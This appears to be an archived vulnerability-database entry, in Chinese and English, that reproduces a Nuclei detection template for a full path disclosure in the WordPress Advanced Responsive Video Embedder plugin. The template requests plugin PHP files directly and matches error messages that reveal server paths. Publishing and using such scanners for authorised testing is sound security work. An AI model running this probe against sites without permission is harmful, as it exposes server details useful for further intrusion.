---
title: 'wp-advanced-responsive-video-embedder-fpd: WordPress Advanced Responsive Video Embedder - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Advanced Responsive Video Embedder
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-advanced-responsive-video-embedder-fpd.yaml
biupoc_url: https://poc.biu.life/ti/4lTaSl74f-8sq4UhzxYlAheJVwTGqAzQ1bN_360zvhBtfStMBb_7_OQd0iQYJzXX0r2oq18Kvs8EGY0vrNRs6fdBxKXgM7LxrxnnbRI_Zq--dnSRaeaC0ewCH70PlRdYG-WqkpxhA6LuQTMJgw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-advanced-responsive-video-embedder-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20920929379
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/5087c270ea686d77319c89deaa10a6dd6e7af6e2
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20920796012
---

# wp-advanced-responsive-video-embedder-fpd: WordPress Advanced Responsive Video Embedder - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4lTaSl74f-8sq4UhzxYlAheJVwTGqAzQ1bN_360zvhBtfStMBb_7_OQd0iQYJzXX0r2oq18Kvs8EGY0vrNRs6fdBxKXgM7LxrxnnbRI_Zq--dnSRaeaC0ewCH70PlRdYG-WqkpxhA6LuQTMJgw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Advanced Responsive Video Embedder
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Advanced Responsive Video Embedder plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-advanced-responsive-video-embedder-fpd

info:
  name: WordPress Advanced Responsive Video Embedder - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Advanced Responsive Video Embedder plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/advanced-responsive-video-embedder/
  metadata:
    verified: true
    max-request: 2
    publicwww-query: "/wp-content/plugins/advanced-responsive-video-embedder/"
  tags: wp,wordpress,wp-plugin,fpd,advanced-iframe,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/advanced-responsive-video-embedder/php/init.php"
      - "{{BaseURL}}/wp-content/plugins/advanced-responsive-video-embedder/advanced-responsive-video-embedder.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
          - 'contains(body, "advanced-responsive-video-embedder")'
          - 'status_code == 200 || status_code == 500'
        condition: and
# digest: 490a0046304402202350a2cdf4f826c1e3cdbad9db4ae345f130db2b849ee3a7d9af815260d83ffb02203bca9a398fd1e7a0372b7cbc0424cabd2b5ffd72192e5d64413324b33559bb16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-advanced-responsive-video-embedder-fpd-wordpress-advanced-responsive-video-embedder-ful.yaml`](../../pocs/2026/2026_wp-advanced-responsive-video-embedder-fpd-wordpress-advanced-responsive-video-embedder-ful.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-advanced-responsive-video-embedder-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20920929379
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/5087c270ea686d77319c89deaa10a6dd6e7af6e2
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20920796012
